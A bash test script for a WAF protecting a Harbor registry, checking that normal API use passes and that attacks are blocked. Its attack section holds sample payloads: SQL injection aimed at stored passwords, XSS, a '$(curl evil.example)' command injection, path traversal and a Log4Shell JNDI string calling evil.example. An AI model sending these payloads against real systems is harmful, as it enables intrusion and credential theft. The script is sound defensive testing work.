#!/usr/bin/env bash
# Checks a running Harbor behind the WAF: normal use must pass, attacks must be blocked.
# Usage: HARBOR_PASSWORD=... waf/test.sh https://registry.example.com [--insecure]
# Needs curl. Creates one label and deletes it again. Run it after every change to
# harbor-crs.conf and after every WAF version update. With BunkerWeb the last check fails:
# it does not inspect upload URLs, see README.md.
set -u
url=${1:?usage: HARBOR_PASSWORD=... $0 URL [--insecure]}
url=${url%/}
: "${HARBOR_PASSWORD:?set HARBOR_PASSWORD}"
tls=()
[ "${2:-}" = --insecure ] && tls=(-k)
user=${HARBOR_USER:-admin}
fail=0

# Prints "harbor <status>" when Harbor itself answered (it adds X-Request-Id), else "waf <status>"
request() {
  curl -s "${tls[@]}" --path-as-is -m 30 -o /dev/null -D - "$@" | tr -d '\r' | awk '
    /^HTTP\// { code = $2; who = "waf" }
    tolower($1) == "x-request-id:" { who = "harbor" }
    END { print (who ? who : "waf"), (code ? code : "no-answer") }'
}
check() { # want name curl-args...
  local want=$1 name=$2 got got_who
  shift 2
  got=$(request "$@")
  # A block is a 403, 405 or 413 without Harbor. 429 is the rate limit and proves nothing
  # about the rules; 200 is the portal serving its start page for an unknown path.
  case "$got" in
    "waf 403" | "waf 405" | "waf 413") got_who=waf ;;
    harbor*) got_who=harbor ;;
    *) got_who=other ;;
  esac
  if [ "$got_who" = "$want" ]; then
    echo "ok    $name ($got)"
  else
    echo "FAIL  $name: expected $want, got $got"
    fail=1
  fi
}
pass() { check harbor "$@" -u "$user:$HARBOR_PASSWORD"; }
block() { check waf "$@"; }
json=(-H 'Content-Type: application/json')
api=$url/api/v2.0

echo "Normal use"
pass "API" "$api/projects"
pass "search for an image named like a command" "$api/projects?q=name%3D%7Bbash%20python%7D"
pass "pull busybox" "$url/v2/library/busybox/manifests/latest"
pass "tag that looks like a file" "$url/v2/library/app/manifests/backup.sql"
pass "layer upload (PATCH, binary)" -X PATCH -H 'Content-Type: application/octet-stream' \
  --data-binary $'\x1f\x8b\x08\x00&=\x00;' "$url/v2/library/app/blobs/uploads/none"
pass "settings (PUT)" -X PUT "${json[@]}" -d '{}' "$api/configurations"
pass "registry at a LAN address" -X POST "${json[@]}" \
  -d '{"type":"none","url":"http://192.168.1.5:5000"}' "$api/registries/ping"
pass "password with special characters" -X PUT "${json[@]}" \
  -d "{\"old_password\":\"x'--;\$(id)|/etc/passwd\",\"new_password\":\"x\"}" "$api/users/0/password"
# No name, so Harbor answers 400 and creates nothing
pass "webhook with two secrets" "${json[@]}" -d "{\"name\":\"\",\"targets\":[{\"auth_header\":\"x'--;\$(id)\"},{\"auth_header\":\"x'--;\$(id)\"}]}" \
  "$api/projects/library/webhook/policies"
label="waf-test-$$"
pass "description with a shell command" "${json[@]}" \
  -d "{\"name\":\"$label\",\"scope\":\"g\",\"description\":\"run: docker run -v \$(pwd):/src app\"}" "$api/labels"
id=$(curl -s "${tls[@]}" -m 30 -u "$user:$HARBOR_PASSWORD" "$api/labels?scope=g&name=$label" | grep -oE '"id": ?[0-9]+' | grep -oE '[0-9]+' | head -1)
if [ -n "$id" ]; then
  pass "delete" -X DELETE "$api/labels/$id"
else
  echo "FAIL  delete: label $label not found, remove it by hand if it exists"
  fail=1
fi

echo "Attacks"
block "SQL injection" "$api/projects?name=x'%20UNION%20SELECT%20password%20FROM%20harbor_user--"
block "SQL injection in JSON" "${json[@]}" -d "{\"project_name\":\"x' UNION SELECT password FROM harbor_user-- -\"}" "$api/projects"
block "XSS" "$api/projects?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
block "shell command in the search field" "$api/projects?q=name%3D~%24(curl%20evil.example)"
block "path traversal" "$url/v2/../api/v2.0/projects"
block "Log4Shell in a header" -A "\${jndi:ldap://evil.example/a}" "$api/ping"
block "scanner" -A 'sqlmap/1.8' "$api/ping"
block "secret file" "$url/.git/config"
block "sign-in page under another address" -X POST "$url/c/login.json"
block "TRACE" -X TRACE "$api/ping"
block "attack in an upload URL" -X PATCH -H 'Content-Type: application/octet-stream' --data-binary x \
  "$url/v2/library/app/blobs/uploads/none?_state=x'%20UNION%20SELECT%20password%20FROM%20harbor_user--"

[ $fail = 0 ] && echo "All checks passed"
exit $fail
